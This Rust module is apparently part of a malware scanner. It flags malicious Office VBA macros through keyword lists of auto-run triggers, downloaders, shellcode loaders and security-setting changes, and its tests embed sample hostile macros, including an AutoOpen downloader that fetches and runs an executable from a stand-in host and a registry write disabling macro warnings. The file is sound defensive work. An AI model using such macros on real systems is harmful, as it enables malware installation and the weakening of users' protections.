//! What a document's VBA macros would do once enabled, judged from their source code.

use std::collections::HashSet;

use crate::scanner::Match;

type Signs = &'static [(&'static str, &'static str)];

const AUTO_RUN: &[&str] = &[
    "autoopen", "autoexec", "autonew", "autoclose", "autoexit", "auto_open", "auto_close", "document_open", "document_close",
    "document_new", "document_beforeclose", "documentopen", "documentbeforeclose", "workbook_open", "workbook_activate",
    "workbook_beforeclose", "workbook_deactivate",
];
/// ActiveX control events that fire by themselves as soon as the document is shown.
/// Malicious documents use them to avoid the well-known auto-open names.
const AUTO_EVENTS: &[&str] = &["_layout", "_painted", "_gotfocus"];

const RUNS: Signs = &[
    ("shell", "Shell"), ("shellexecute", "ShellExecute"), ("shellexecutea", "ShellExecute"), ("shellexecutew", "ShellExecute"),
    ("createprocessa", "CreateProcess"), ("createprocessw", "CreateProcess"), ("winexec", "WinExec"), ("macscript", "MacScript"),
    ("executeexcel4macro", "ExecuteExcel4Macro"), ("wscript.shell", "WScript.Shell"), ("shell.application", "Shell.Application"),
    ("win32_process", "Win32_Process"), ("powershell", "PowerShell"), ("pwsh", "PowerShell"), ("cmd.exe", "cmd.exe"),
    ("cmd /c", "cmd"), ("cmd /k", "cmd"), ("mshta", "mshta"), ("rundll32", "rundll32"), ("regsvr32", "regsvr32"),
    ("certutil", "certutil"), ("bitsadmin", "bitsadmin"), ("wscript.exe", "wscript"), ("cscript.exe", "cscript"),
    ("schtasks", "schtasks"), ("wmic", "wmic"),
];
const DOWNLOADS: Signs = &[
    ("urldownloadtofile", "URLDownloadToFile"), ("urldownloadtofilea", "URLDownloadToFile"), ("urldownloadtofilew", "URLDownloadToFile"),
    ("microsoft.xmlhttp", "XMLHTTP"), ("msxml2.xmlhttp", "XMLHTTP"), ("msxml2.serverxmlhttp", "ServerXMLHTTP"),
    ("winhttp.winhttprequest", "WinHttpRequest"), ("internetopen", "InternetOpen"), ("internetopena", "InternetOpen"),
    ("internetopenw", "InternetOpen"), ("internetopenurla", "InternetOpenUrl"), ("internetopenurlw", "InternetOpenUrl"),
    ("internetreadfile", "InternetReadFile"), ("net.webclient", "Net.WebClient"), ("downloadfile", "DownloadFile"),
    ("downloadstring", "DownloadString"), ("downloaddata", "DownloadData"), ("invoke-webrequest", "Invoke-WebRequest"),
    ("start-bitstransfer", "Start-BitsTransfer"), ("/transfer", "bitsadmin /transfer"),
];
const WRITES: Signs = &[
    ("adodb.stream", "ADODB.Stream"), ("savetofile", "SaveToFile"), ("createtextfile", "CreateTextFile"),
    ("scripting.filesystemobject", "FileSystemObject"), (" for binary", "Open For Binary"), ("put #", "Put #"),
];
const ALLOCATES: Signs = &[
    ("virtualalloc", "VirtualAlloc"), ("virtualallocex", "VirtualAllocEx"), ("ntallocatevirtualmemory", "NtAllocateVirtualMemory"),
    ("zwallocatevirtualmemory", "ZwAllocateVirtualMemory"),
];
/// Ways to start machine code once it is in memory, including Windows functions that take
/// a callback and are abused to jump into it.
const STARTS_CODE: Signs = &[
    ("createthread", "CreateThread"), ("createremotethread", "CreateRemoteThread"), ("queueuserapc", "QueueUserAPC"),
    ("writeprocessmemory", "WriteProcessMemory"), ("enumsystemcodepagesa", "EnumSystemCodePages"),
    ("enumsystemcodepagesw", "EnumSystemCodePages"), ("enumdateformatsa", "EnumDateFormats"), ("enumdateformatsw", "EnumDateFormats"),
    ("enumtimeformatsa", "EnumTimeFormats"), ("enumtimeformatsw", "EnumTimeFormats"), ("enumsystemlocalesa", "EnumSystemLocales"),
    ("enumsystemlocalesw", "EnumSystemLocales"), ("enumuilanguagesa", "EnumUILanguages"), ("enumuilanguagesw", "EnumUILanguages"),
];
const SECURITY_SETTINGS: Signs = &[
    ("vbawarnings", "VBAWarnings"), ("accessvbom", "AccessVBOM"), ("disableattachementsinpv", "Protected View"),
    ("disableinternetfilesinpv", "Protected View"), ("disableunsafelocationsinpv", "Protected View"),
];
const REGISTRY_WRITES: Signs = &[
    ("regwrite", "RegWrite"), ("setdwordvalue", "SetDWORDValue"), ("setstringvalue", "SetStringValue"),
    ("regsetvalueexa", "RegSetValueEx"), ("regsetvalueexw", "RegSetValueEx"), ("reg add", "reg add"),
];
const SPREADS: Signs = &[("insertlines", "InsertLines"), ("addfromstring", "AddFromString"), ("addfromfile", "AddFromFile")];

const MANY_CHR: usize = 40;
const LONG_ENCODED: usize = 200;

struct Code {
    lower: String,
    words: HashSet<String>,
    auto_run: Vec<String>,
    chr_calls: usize,
    longest_encoded: usize,
}

impl Code {
    fn new(sources: &[&str]) -> Self {
        let raw: String = sources.iter().map(|s| strip_comments(s)).collect::<Vec<_>>().join("\n");
        let lower = raw.to_lowercase();
        let words: HashSet<String> = lower.split(|c: char| !(c.is_alphanumeric() || c == '_')).filter(|w| !w.is_empty()).map(str::to_owned).collect();
        let chr_calls = lower.split(|c: char| !(c.is_alphanumeric() || c == '_')).filter(|w| matches!(*w, "chr" | "chrw" | "chrb")).count();
        let mut auto_run: Vec<String> = Vec::new();
        for name in procedures(&raw) {
            let low = name.to_lowercase();
            if (AUTO_RUN.contains(&low.as_str()) || AUTO_EVENTS.iter().any(|e| low.ends_with(e))) && !auto_run.iter().any(|n| n.eq_ignore_ascii_case(name)) {
                auto_run.push(name.to_owned());
            }
        }
        Self { longest_encoded: longest_encoded_run(&raw), lower, words, auto_run, chr_calls }
    }

    fn has(&self, needle: &str) -> bool {
        if needle.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') { self.words.contains(needle) } else { self.lower.contains(needle) }
    }

    fn seen(&self, signs: Signs) -> Vec<&'static str> {
        let mut out: Vec<&'static str> = Vec::new();
        for &(needle, shown) in signs {
            if self.has(needle) && !out.contains(&shown) {
                out.push(shown);
            }
        }
        out
    }

    fn obfuscation(&self) -> Vec<&'static str> {
        let mut out = Vec::new();
        if self.chr_calls >= MANY_CHR {
            out.push("many Chr() calls");
        }
        if self.has("strreverse") {
            out.push("StrReverse");
        }
        if self.has("callbyname") {
            out.push("CallByName");
        }
        if self.longest_encoded >= LONG_ENCODED {
            out.push("long encoded text");
        }
        out
    }
}

fn strip_comments(source: &str) -> String {
    let mut out = String::with_capacity(source.len());
    for line in source.lines() {
        let start = line.trim_start();
        let is_rem = start.get(..3).is_some_and(|w| w.eq_ignore_ascii_case("rem")) && start.get(3..).is_some_and(|r| r.is_empty() || r.starts_with(char::is_whitespace));
        if is_rem || start.starts_with("Attribute VB_") {
            out.push('\n');
            continue;
        }
        let mut in_string = false;
        for c in line.chars() {
            match c {
                '"' => in_string = !in_string,
                '\'' if !in_string => break,
                _ => {}
            }
            out.push(c);
        }
        out.push('\n');
    }
    out
}

fn procedures(code: &str) -> impl Iterator<Item = &str> {
    code.lines().filter_map(|line| {
        let mut rest = line.trim_start();
        loop {
            let lower = rest.get(..8).unwrap_or(rest).to_ascii_lowercase();
            let Some(skip) = ["private ", "public ", "friend ", "static "].iter().find(|p| lower.starts_with(*p)) else { break };
            rest = rest[skip.len()..].trim_start();
        }
        let lower = rest.get(..9).unwrap_or(rest).to_ascii_lowercase();
        let after = if lower.starts_with("sub ") {
            &rest[4..]
        } else if lower.starts_with("function ") {
            &rest[9..]
        } else {
            return None;
        };
        let after = after.trim_start();
        let end = after.find(|c: char| !(c.is_alphanumeric() || c == '_')).unwrap_or(after.len());
        (end > 0).then(|| &after[..end])
    })
}

fn longest_encoded_run(code: &str) -> usize {
    let (mut best, mut run) = (0, 0);
    for b in code.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=') {
            run += 1;
            best = best.max(run);
        } else {
            run = 0;
        }
    }
    best
}

fn evidence(groups: &[&[&str]]) -> String {
    let mut all: Vec<&str> = Vec::new();
    for g in groups {
        for s in *g {
            if !all.contains(s) {
                all.push(s);
            }
        }
    }
    if all.is_empty() { String::new() } else { format!(" Seen in the code: {}.", all.join(", ")) }
}

fn finding(rule: &str, title: &str, severity: &str, description: String) -> Match {
    Match { rule: rule.into(), title: title.into(), severity: severity.into(), description, inside: String::new() }
}

/// Judges the source of every module in one VBA project. Returns nothing when the
/// project has no actual code, so documents with empty macro storage stay quiet.
pub(crate) fn assess(modules: &[(&str, &str)]) -> Vec<Match> {
    let with_code: Vec<&(&str, &str)> = modules.iter().filter(|(_, src)| strip_comments(src).lines().any(|l| !l.trim().is_empty())).collect();
    if with_code.is_empty() {
        return Vec::new();
    }
    let code = Code::new(&with_code.iter().map(|(_, src)| *src).collect::<Vec<_>>());
    let names: Vec<&str> = with_code.iter().map(|(name, _)| *name).collect();
    let auto: Vec<&str> = code.auto_run.iter().map(String::as_str).collect();
    let (runs, downloads, writes) = (code.seen(RUNS), code.seen(DOWNLOADS), code.seen(WRITES));
    let (allocates, starts) = (code.seen(ALLOCATES), code.seen(STARTS_CODE));
    let (security, registry, spreads, hidden) = (code.seen(SECURITY_SETTINGS), code.seen(REGISTRY_WRITES), code.seen(SPREADS), code.obfuscation());
    let when = if auto.is_empty() { "once someone runs it" } else { "as soon as the document opens and macros are enabled" };

    let mut out = vec![finding(
        "BTA_Macro_Present",
        "Office macros",
        "info",
        format!("Contains VBA macro code in {}. Office only runs macros after you select Enable Content.", names.join(", ")),
    )];
    if !security.is_empty() && !registry.is_empty() {
        out.push(finding(
            "BTA_Macro_Disables_Security",
            "Macro switches off Office macro protection",
            "malicious",
            format!("The macro changes the Office security settings that block macros, so later malicious documents run without any warning.{}", evidence(&[&security, &registry])),
        ));
    }
    if !allocates.is_empty() && !starts.is_empty() {
        out.push(finding(
            "BTA_Macro_Shellcode",
            "Macro runs machine code in memory",
            "malicious",
            format!("The macro reserves memory with low-level Windows functions and starts raw machine code in it, a way to load malware without ever saving a file.{}", evidence(&[&allocates, &starts])),
        ));
    }
    if !downloads.is_empty() && !(runs.is_empty() && writes.is_empty()) {
        out.push(finding(
            "BTA_Macro_Downloader",
            "Macro downloads and runs a file",
            if auto.is_empty() { "suspicious" } else { "malicious" },
            format!("The macro fetches something from the internet and saves or starts it {when}. This is how most malicious documents install malware.{}", evidence(&[&auto, &downloads, &runs, &writes])),
        ));
    } else if !auto.is_empty() && !runs.is_empty() {
        out.push(finding(
            "BTA_Macro_AutoRun_Program",
            "Macro starts programs when the document opens",
            "suspicious",
            format!("As soon as macros are enabled, the macro starts other programs or commands. Ordinary documents have no reason to do that.{}", evidence(&[&auto, &runs])),
        ));
    } else if !auto.is_empty() && !hidden.is_empty() {
        out.push(finding(
            "BTA_Macro_Hidden_AutoRun",
            "Hidden macro code runs when the document opens",
            "suspicious",
            format!("The macro runs automatically and scrambles its own text so it can't be read, which normal documents don't do.{}", evidence(&[&auto, &hidden])),
        ));
    }
    if !auto.is_empty() && !spreads.is_empty() {
        out.push(finding(
            "BTA_Macro_Spreads",
            "Macro writes macro code into other documents",
            "suspicious",
            format!("When the document opens, the macro adds code to other documents or templates, the way macro viruses spread.{}", evidence(&[&auto, &spreads])),
        ));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(src: &str) -> Vec<String> {
        assess(&[("Module1", src)]).into_iter().map(|m| format!("{}:{}", m.rule, m.severity)).collect()
    }

    #[test]
    fn ordinary_macros_only_get_a_note() {
        let src = "Attribute VB_Name = \"Module1\"\r\nSub FormatReport()\r\n    ' Shell out to nothing, just formatting\r\n    Range(\"A1\").Value = \"Total\" & Chr(10) & \"Sum\"\r\n    Range(\"A1\").Font.Bold = True\r\nEnd Sub\r\n";
        assert_eq!(rules(src), ["BTA_Macro_Present:info"]);
    }

    #[test]
    fn empty_macro_storage_is_quiet() {
        assert!(assess(&[("ThisDocument", "Attribute VB_Name = \"ThisDocument\"\r\nAttribute VB_Base = \"1Normal.ThisDocument\"\r\n")]).is_empty());
    }

    #[test]
    fn auto_open_shell_is_suspicious() {
        let src = "Private Sub Document_Open()\r\n    Shell \"cmd /c calc.exe\", vbHide\r\nEnd Sub\r\n";
        assert_eq!(rules(src), ["BTA_Macro_Present:info", "BTA_Macro_AutoRun_Program:suspicious"]);
    }

    #[test]
    fn auto_open_downloader_is_malicious() {
        let src = "Sub AutoOpen()\r\nSet x = CreateObject(\"MSXML2.XMLHTTP\")\r\nx.Open \"GET\", \"http://example.invalid/a.exe\", False\r\nx.Send\r\nSet s = CreateObject(\"ADODB.Stream\")\r\ns.SaveToFile Environ(\"TEMP\") & \"\\a.exe\"\r\nCreateObject(\"WScript.Shell\").Run Environ(\"TEMP\") & \"\\a.exe\"\r\nEnd Sub\r\n";
        let found = assess(&[("Module1", src)]);
        let d = found.iter().find(|m| m.rule == "BTA_Macro_Downloader").expect("downloader");
        assert_eq!(d.severity, "malicious");
        assert!(d.description.contains("AutoOpen") && d.description.contains("XMLHTTP"), "{}", d.description);
    }

    #[test]
    fn shellcode_runner_is_malicious_but_memory_copies_alone_are_not() {
        let runner = "Private Declare PtrSafe Function VirtualAlloc Lib \"kernel32\" (ByVal a As LongPtr, ByVal b As Long, ByVal c As Long, ByVal d As Long) As LongPtr\r\nPrivate Declare PtrSafe Function CreateThread Lib \"kernel32\" (ByVal a As Long, ByVal b As Long, ByVal c As LongPtr, d As Long, ByVal e As Long, f As Long) As LongPtr\r\nSub Workbook_Open()\r\nEnd Sub\r\n";
        assert!(rules(runner).contains(&"BTA_Macro_Shellcode:malicious".to_owned()));
        let copier = "Private Declare PtrSafe Sub RtlMoveMemory Lib \"kernel32\" (d As Any, s As Any, ByVal n As LongPtr)\r\nSub Copy()\r\nRtlMoveMemory a, b, 4\r\nEnd Sub\r\n";
        assert_eq!(rules(copier), ["BTA_Macro_Present:info"]);
    }

    #[test]
    fn turning_off_macro_security_is_malicious() {
        let src = "Sub Workbook_Open()\r\nCreateObject(\"WScript.Shell\").RegWrite \"HKCU\\Software\\Microsoft\\Office\\16.0\\Excel\\Security\\VBAWarnings\", 1, \"REG_DWORD\"\r\nEnd Sub\r\n";
        assert!(rules(src).contains(&"BTA_Macro_Disables_Security:malicious".to_owned()));
    }

    #[test]
    fn comments_and_activex_triggers() {
        let commented = "Sub AutoOpen()\r\n' Shell \"calc\"\r\nRem PowerShell is not used here\r\nMsgBox \"it's fine\"\r\nEnd Sub\r\n";
        assert_eq!(rules(commented), ["BTA_Macro_Present:info"]);
        let hidden = format!("Private Sub InkPicture1_Painted(ByVal h As Long, ByVal r As Any)\r\nx = StrReverse(\"{}\")\r\nEnd Sub\r\n", "A".repeat(250));
        assert_eq!(rules(&hidden), ["BTA_Macro_Present:info", "BTA_Macro_Hidden_AutoRun:suspicious"]);
    }
}
